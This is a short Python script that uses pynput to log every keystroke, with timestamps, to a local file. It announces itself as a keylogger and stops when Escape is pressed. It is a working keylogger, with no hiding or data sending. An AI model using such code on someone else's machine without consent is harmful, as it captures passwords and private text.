from pynput.keyboard import Key, Listener
import logging

# Configure the log file to capture user keystrokes locally
logging.basicConfig(filename=("keylog.txt"), 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def on_press(key):
    try:
        logging.info(str(key))
    except Exception as e:
        print(f"Logging error: {e}")

def on_release(key):
    # Stop the simulation when the Escape key is pressed
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    print("--- Keylogger Active ---")
    print("Logging to 'keylog.txt'. Press ESC to stop.")
    listener.join()